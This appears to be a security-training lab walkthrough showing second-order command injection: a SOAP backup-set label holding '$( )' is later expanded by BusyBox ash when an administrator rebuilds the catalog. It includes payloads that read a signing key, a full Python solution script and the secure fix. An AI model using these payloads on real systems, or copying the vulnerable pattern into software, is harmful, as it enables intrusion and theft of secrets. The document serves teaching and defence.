# Walkthrough — Legacy agent service: a backup label the catalog rebuild runs

**Accounts:** `marcus.chen` (Operator) and `dana.whitfield` (Administrator) · **APIs:** SOAP 1.1
`http://127.0.0.1:8480/soap/BackupCatalog?wsdl`, REST `http://127.0.0.1:8480/api/v2` · **Worker:**
`catalog-agent-01` (Alpine, `/bin/sh` = BusyBox ash)

**Insane — the chain:**

| Step | Through | Needs | Gives |
|---|---|---|---|
| 1. List the sets, read the catalog | SOAP `ListBackupSets`, `GetCatalog` | the operator's key | set ids, the catalog format |
| 2. Label a set | SOAP `AnnotateBackupSet` (the key step) | a set id | a stored label; the catalog goes out of date |
| 3. Ask for the catalog again | SOAP `GetCatalog` | — | a fault naming the rebuild route |
| 4. Copy the administrator's key | normal pages: sign in as `dana.whitfield`, **My account** | that account's password | an administrator's API key |
| 5. Rebuild the catalog | REST `POST /api/v2/admin/backup-catalog/rebuild` (another API) | the administrator's key | the label run through BusyBox ash |
| 6. Read the catalog | SOAP `GetCatalog` | the operator's key | what the label's command printed |

Techniques: **second-order injection** (the label is stored by one request and run by a later one, in another
API, by another role) and **basic command substitution** (`$( )` still expands between double quotes).

## 1. Read the WSDL and use the service

1. Sign in to NexaOps as `marcus.chen`, open **Developers** and copy your key, then fetch the WSDL:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # marcus.chen's key
   export NX=http://127.0.0.1:8480
   curl -s "$NX/soap/BackupCatalog?wsdl"
   ```

   `ListBackupSets`, `AnnotateBackupSet(setId, label)` — "changes a backup set's label. The catalog shows it after
   the next rebuild." — and `GetCatalog`, "a soap:Server fault while it is out of date". The documentation adds
   that the catalog "is rebuilt from the sets and their labels every night at 05:00, or at once by an
   administrator".

2. A helper, as in the other SOAP labs:

   ```bash
   bc() {   # bc <operation> <body XML>
     curl -s -H 'Content-Type: text/xml; charset=utf-8' \
       -H "SOAPAction: \"urn:nexaops:agent:backupcatalog:v1/$1\"" --data-binary @- "$NX/soap/BackupCatalog" <<EOF
   <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:backupcatalog:v1">
     <soapenv:Header>
       <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
         <wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>
           <wsse:Password Type="PasswordText">$NEXAOPS_API_KEY</wsse:Password></wsse:UsernameToken>
       </wsse:Security>
     </soapenv:Header>
     <soapenv:Body>$2</soapenv:Body>
   </soapenv:Envelope>
   EOF
   }
   label() {  # label <set id> <label text, XML-escaped>
     bc AnnotateBackupSet "<t:AnnotateBackupSet><t:setId>$1</t:setId><t:label>$2</t:label></t:AnnotateBackupSet>"
   }
   bc ListBackupSets '<t:ListBackupSets/>'
   bc GetCatalog '<t:GetCatalog/>'
   ```

   Four sets, `BS-1001` to `BS-1004` (operations shares, databases, network configurations, monitoring), each
   with a schedule, a retention and a label. The catalog is one line per set — the set id, two spaces, the
   label — under a header:

   ```xml
   <agent>catalog-agent-01</agent><lines>
     <item># NexaOps backup catalog - built 2026-12-03T02:10:04Z by catalog-agent-01</item>
     <item># set      label</item>
     <item>BS-1001  Operations file shares (files-01)</item>
     <item>BS-1002  PostgreSQL dumps db-01 and db-02</item>
     <item>BS-1003  Switch and firewall configurations</item>
     <item>BS-1004  mon-01 time series and dashboards</item></lines>
   ```

## 2. Label a set, and follow the fault

3. Label a set and ask for the catalog:

   ```bash
   label BS-1003 'Core switch configs (ask network team)'
   bc GetCatalog '<t:GetCatalog/>'
   ```

   The label is stored (`<labelledBy>marcus.chen</labelledBy><catalogStale>true</catalogStale>`), and the catalog
   is no longer served:

   ```xml
   <faultcode>soap:Server</faultcode><faultstring>The backup catalog is out of date: a backup set was annotated at
   2026-12-03T14:26:51Z and the catalog has not been rebuilt since.</faultstring>
   <detail><message>The catalog is rebuilt nightly or by an administrator
   (POST /api/v2/admin/backup-catalog/rebuild).</message></detail>
   ```

4. That route is in the Automation API reference (`/api`, tag **Administration**: "Rebuild the backup catalog …
   Administrators only."). With your key:

   ```bash
   curl -s -X POST -H "Authorization: Bearer $NEXAOPS_API_KEY" $NX/api/v2/admin/backup-catalog/rebuild
   ```

   ```json
   {"error": {"code": "forbidden", "message": "Rebuilding the backup catalog is an administrator task."}}
   ```

5. The lab gives you both accounts. Sign in to NexaOps as `dana.whitfield` (in another browser profile or a
   private window) and copy the key from **My account → API access**:

   ```bash
   export ADMIN_KEY=nxo_live_...              # dana.whitfield's key
   rebuild() { curl -s -X POST -H "Authorization: Bearer $ADMIN_KEY" $NX/api/v2/admin/backup-catalog/rebuild; }
   rebuild
   bc GetCatalog '<t:GetCatalog/>'
   ```

   `{"agent": "catalog-agent-01", "builtAt": "…", "rebuilt": true, "sets": 4, "warnings": []}`, and the catalog
   now shows `BS-1003  Core switch configs (ask network team)`.

## 3. Map the label check and the rebuild

6. What may a label hold?

   ```bash
   label BS-1001 'Ops shares; id'        # soap:Client: label may not contain ; | & or line breaks.
   label BS-1001 'Ops shares | id'       # the same
   label BS-1001 'Ops shares &amp;&amp; id'   # the same (the XML escape decodes to &&)
   ```

   Separators and line breaks are refused, and so are labels over 120 characters. Nothing else is.

7. How does the rebuild write a label? Store one with an unbalanced double quote and rebuild:

   ```bash
   label BS-1001 'Ops "shares'
   rebuild
   ```

   ```json
   {"agent": "catalog-agent-01", "builtAt": "…", "rebuilt": true, "sets": 4,
    "warnings": ["/bin/sh: syntax error: unterminated quoted string"]}
   ```

   A shell parses the label — `/bin/sh`, inside a double-quoted string. On an Alpine agent that is BusyBox ash,
   and the catalog's format suggests the command: `echo "BS-1001  <label>" >> catalog.txt`, once per set.

8. Between double quotes a POSIX shell still performs parameter expansion and command substitution: `$VAR`,
   `$(…)` and backticks. None of them needs a separator.

## 4. Execute the objective

9. First find the key. Store a command substitution as the label, rebuild as the administrator, read the
   catalog as the operator:

   ```bash
   label BS-1001 'Ops shares $(ls conf)'
   rebuild
   bc GetCatalog '<t:GetCatalog/>'
   ```

   ```xml
   <item>BS-1001  Ops shares catalog.conf</item><item>catalog.key</item>
   <item>BS-1002  PostgreSQL dumps db-01 and db-02</item>
   ```

   `ls` printed one name per line, and both landed in the catalog.

10. Then read it:

    ```bash
    label BS-1001 'Ops shares $(cat conf/catalog.key)'
    rebuild
    bc GetCatalog '<t:GetCatalog/>'
    ```

    ```xml
    <item>BS-1001  Ops shares bck-d6de1d73d0077d42b300ad06</item>
    ```

    That is the catalog signing key (yours differs: it is rotated on every reset). Put the label back afterwards:
    `label BS-1001 'Operations file shares (files-01)'` and `rebuild`.

## Why it works

The label check runs when the label is stored and looks for command separators; the label is used later, by
another operation, in another API, by another role, when the rebuild runs
`echo "{set id}  {label}" >> catalog.txt` with `/bin/sh -c` for every set. The double quotes around the label
keep spaces together but do not stop expansion: BusyBox ash runs `$(cat conf/catalog.key)` and puts its output
in the line. The administrator-only rebuild is a barrier, not a fix — the fault tells every caller where it is,
and an administrator's key is one sign-in away for anyone with the account — and so is the stale-catalog rule.

## How completion is detected

The worker knows the signing key it generated at the last reset. The Academy marks the lab solved when a
`GetCatalog` reply (`catalog.get`) from `catalog-agent-01` contains that key, in vulnerable mode. A key written
into the catalog but never read back does not count yet; any `GetCatalog` after the rebuild does.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure** (the reset restores the sets and the catalog).
2. `label BS-1003 'Core switch configs (ask network team)'`, `rebuild` and `GetCatalog` still work.
3. `label BS-1001 'Ops shares $(ls conf)'` now gets a `soap:Client` fault, "label may contain letters, digits,
   spaces and . , : ( ) / @ + _ - (up to 120 characters).", and nothing is stored. A label stored earlier is
   written into the catalog as text, `$(…)` and all.

## Why the fix works

```python
LABEL_RE = re.compile(r"[A-Za-z0-9 .,:()/@+_-]{0,120}")      # checked when a label is stored

lines = [header]
lines += [f"{entry['id']}  {entry['label']}\n" for entry in _sets(ctx)]
ctx.path(CATALOG).write_text("".join(lines), "utf-8")       # the agent writes the file itself
```

The agent writes the catalog in Python, so a label is a line of text in a file and never part of a command line,
whatever it holds and whenever it was stored. The allowlist says what a label *is*, so no `$`, quote or backtick
is stored in the first place. Keeping the fault's detail to what the client can act on would not have fixed the
command line, but it would have kept the route out of every partner tool's log.

## Solution script

`solve.py` (Python 3, standard library only) does every step above: it signs in as both users, each with its own
cookie jar, copies both keys from My account, lists the sets, shows the separator refusal, stores the
`$(ls conf)` label, shows the stale-catalog fault and the operator's `403`, rebuilds with the administrator's key,
finds the key file, reads it the same way and puts the label back. Run it with
`python3 solve.py --url http://127.0.0.1:8480`.

```python
#!/usr/bin/env python3
"""Lab 54 solution: a backup-set label the catalog rebuild expands.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen and as the administrator dana.whitfield (each with its own cookie jar) and copies both API
keys from My account. As the operator it labels a backup set through the BackupCatalog SOAP service with a
$( ) command substitution, which the label check lets through; GetCatalog's fault names the administrators'
rebuild route, the rebuild pastes every label into an echo command line for BusyBox ash, and the next GetCatalog
returns what the substitution printed: first the conf folder, then the catalog signing key. Standard library only.
"""
from __future__ import annotations

import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET
from xml.sax.saxutils import escape

PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
CSRF = re.compile(r'name="csrf-token" content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"'
                  r'|value="([^"]+)"\s+name="csrf_token"')
NS = "urn:nexaops:agent:backupcatalog:v1"
SOAP11 = "http://schemas.xmlsoap.org/soap/envelope/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
WSU = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-utility-1.0.xsd"
OPERATOR, ADMIN = "marcus.chen", "dana.whitfield"
SET_ID = "BS-1001"


def fail(message: str) -> None:
    print(f"[-] {message}")
    sys.exit(1)


def api_key(base: str, username: str) -> str:
    """Sign in through the login page like a browser (a cookie jar per user) and copy the key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = next(g for g in CSRF.search(page).groups() if g)
    form = urllib.parse.urlencode({"username": username, "password": PASSWORD, "csrf_token": token}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', opener.open(f"{base}/account", timeout=30).read().decode())
    if not match:
        fail(f"could not sign in as {username}")
    return match.group(1)


def soap(base: str, key: str, operation: str, body: str):
    """Call BackupCatalog as the operator. Returns (reply element, None) or (None, fault text)."""
    envelope = (f'<soapenv:Envelope xmlns:soapenv="{SOAP11}" xmlns:t="{NS}" xmlns:wsse="{WSSE}" xmlns:wsu="{WSU}">'
                f"<soapenv:Header><wsse:Security><wsse:UsernameToken><wsse:Username>{OPERATOR}</wsse:Username>"
                f'<wsse:Password Type="PasswordText">{key}</wsse:Password></wsse:UsernameToken></wsse:Security>'
                f"</soapenv:Header><soapenv:Body>{body}</soapenv:Body></soapenv:Envelope>")
    request = urllib.request.Request(f"{base}/soap/BackupCatalog", data=envelope.encode(), method="POST",
                                     headers={"Content-Type": "text/xml; charset=utf-8",
                                              "SOAPAction": f'"{NS}/{operation}"'})
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            data = response.read()
    except urllib.error.HTTPError as exc:
        data = exc.read()
    root = ET.fromstring(data)
    fault = root.find(f".//{{{SOAP11}}}Fault")
    if fault is not None:
        text = fault.findtext("faultstring") or ""
        detail = fault.findtext("detail/message")
        return None, f"{text} {detail}" if detail else text
    return root.find(f".//{{{NS}}}{operation}Response"), None


def rest(method: str, url: str, key: str):
    request = urllib.request.Request(url, method=method, headers={"Authorization": f"Bearer {key}"})
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as exc:
        return exc.code, json.loads(exc.read() or b"{}")


def annotate(base: str, key: str, label: str):
    return soap(base, key, "AnnotateBackupSet",
                f"<t:AnnotateBackupSet><t:setId>{SET_ID}</t:setId><t:label>{escape(label)}</t:label>"
                "</t:AnnotateBackupSet>")


def catalog(base: str, key: str):
    reply, fault = soap(base, key, "GetCatalog", "<t:GetCatalog/>")
    return ([item.text or "" for item in reply.find("lines")] if reply is not None else None), fault


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    base = parser.parse_args().url.rstrip("/")
    operator = api_key(base, OPERATOR)
    print(f"[+] API key of {OPERATOR} copied from My account")

    # 1. The backup sets and the catalog partner tools read.
    reply, fault = soap(base, operator, "ListBackupSets", "<t:ListBackupSets/>")
    if fault:
        fail(f"ListBackupSets refused: {fault}")
    sets = {item.findtext("id"): item.findtext("label") for item in reply.find("sets")}
    original = sets[SET_ID]
    print(f"[+] {len(sets)} backup sets on {reply.findtext('agent')}; {SET_ID} is labelled {original!r}")
    lines, fault = catalog(base, operator)
    if fault:
        fail(f"GetCatalog refused: {fault}")
    print(f"[+] catalog: {lines[0]!r} … {len(lines)} lines")

    # 2. The label check refuses ; | & and line breaks — but not $( ).
    _, fault = annotate(base, operator, "Ops shares; id")
    print(f"[+] label 'Ops shares; id': {fault}")
    _, fault = annotate(base, operator, "Ops shares $(ls conf)")
    if fault:
        fail(f"label refused: {fault}")
    print("[+] label 'Ops shares $(ls conf)' stored")

    # 3. The catalog is now out of date; the fault names the rebuild, which operators may not run.
    _, fault = catalog(base, operator)
    print(f"[+] GetCatalog: {fault}")
    rebuild_url = f"{base}/api/v2/admin/backup-catalog/rebuild"
    status, refused = rest("POST", rebuild_url, operator)
    print(f"[+] rebuild as the operator: {status} {refused.get('error', {}).get('message')}")

    # 4. The administrator's key, from the administrator's own My account page.
    admin = api_key(base, ADMIN)
    print(f"[+] API key of {ADMIN} copied from My account")

    def rebuilt_catalog() -> list[str]:
        status, built = rest("POST", rebuild_url, admin)
        if status != 200:
            fail(f"rebuild refused ({status}): {built.get('error', {}).get('message')}")
        lines, fault = catalog(base, operator)
        if fault:
            fail(f"GetCatalog refused: {fault}")
        return lines

    # 5. The rebuild runs echo "BS-1001  <label>" >> catalog.txt in ash: $( ) runs inside the double quotes.
    lines = rebuilt_catalog()
    start = next(i for i, line in enumerate(lines) if line.startswith(SET_ID))
    block = [lines[start].split("Ops shares", 1)[-1]]
    for line in lines[start + 1:]:                         # ls prints one name per line
        if line.startswith("BS-"):
            break
        block.append(line)
    names = " ".join(block).split()
    print(f"[+] conf holds: {' '.join(names)}")
    key_file = next((name for name in names if name.endswith(".key")), None)
    if key_file is None:
        fail("no key file in conf")

    # 6. Read the key file the same way.
    _, fault = annotate(base, operator, f"Ops shares $(cat conf/{key_file})")
    if fault:
        fail(f"label refused: {fault}")
    lines = rebuilt_catalog()
    secret = next((m.group(0) for line in lines for m in [re.search(r"bck-[0-9a-f]{24}", line)] if m), None)
    annotate(base, operator, original)                     # leave the set's label as it was
    rest("POST", rebuild_url, admin)
    if secret is None:
        fail(f"no key in the catalog: {lines}")
    print(f"[+] backup catalog signing key: {secret}")


if __name__ == "__main__":
    main()
```
